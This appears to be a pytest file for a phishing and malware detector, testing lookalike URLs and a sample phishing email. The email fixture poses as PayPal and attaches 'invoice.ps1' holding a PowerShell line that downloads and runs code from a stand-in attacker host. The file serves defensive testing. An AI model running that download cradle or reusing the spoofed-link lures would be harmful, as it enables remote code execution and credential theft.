"""Link and email checks. Nothing is ever visited."""
import sys
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parents[1]))
import links, malpeel as m


@pytest.mark.parametrize("u", ["https://www.google.com/search?q=a", "https://github.com/a/b", "https://en.wikipedia.org/wiki/X", "https://vimm.net/vault/123", "https://login.microsoftonline.com/x", "https://www.amazon.co.uk/dp/1",
                               "https://store.steampowered.com/app/1", "https://news.bbc.co.uk/", "https://accounts.google.com/signin", "https://example.com/report.pdf", "https://www.chase.com/", "https://discord.gg/abc", "https://pineapple.com/", "http://purchase.example.org/"])
def test_ordinary_links(u):
    assert links.check(u)["score"] < 30, links.check(u)


@pytest.mark.parametrize("u", ["http://paypa1.com/login", "https://paypal.com@bad.example.com/", "https://microsoft-support.example.top/", "http://192.0.2.5/a.exe", "https://githud.com/x", "https://xn--pple-43d.com/", "https://steamcommunlty.com/gift",
                               "https://example.com/setup-installer.exe", "javascript:alert(1)", "https://paypal.com.secure-login.example.xyz/", "https://vimm-downloads.example.com/game.z64.zip"])
def test_tricky_links(u):
    assert links.check(u)["score"] >= 30, links.check(u)


def test_listed_server():
    assert links.check("http://x.bad.example/", {"bad.example": "Group A"})["score"] >= 90


MAIL = b"""From: "PayPal Support" <help@bad.example.com>
Reply-To: other@else.example.org
Subject: Your account has been limited
Date: Tue, 22 Dec 2026 10:00:00 +0000
Authentication-Results: mx.example; spf=fail; dmarc=fail
MIME-Version: 1.0
Content-Type: multipart/mixed; boundary=B

--B
Content-Type: text/html

<p>Verify your account within 24 hours <a href="http://bad.example.com/x">www.paypal.com</a></p>
--B
Content-Type: application/octet-stream
Content-Disposition: attachment; filename="invoice.ps1"

IEX (New-Object Net.WebClient).DownloadString('http://bad.example.com/a')
--B--
"""


def test_phishing_email():
    r = m.analyze(MAIL, "mail.eml")
    text = str(r["why"])
    assert r["real_type"] == "email" and r["verdict"] == "HIGHLY SUSPICIOUS"
    assert "Says it is from paypal" in text and "but goes to" in text and "forged" in text
    assert any("invoice.ps1" in x["how"] for x in r["layers"])


def test_ordinary_email():
    r = m.analyze(b"From: Sam <sam@example.com>\nSubject: Lunch\nDate: Tue, 22 Dec 2026 10:00:00 +0000\nMIME-Version: 1.0\nContent-Type: text/plain\n\nSee https://example.com/menu at noon?\n", "a.eml")
    assert r["real_type"] == "email" and r["score"] < 30


def test_page_gives_no_code_copy():
    web = Path(__file__).parents[1] / "web"
    assert "rebuilt code" not in (web / "app.js").read_text().lower() and "d.source()" not in (web / "worker.js").read_text()
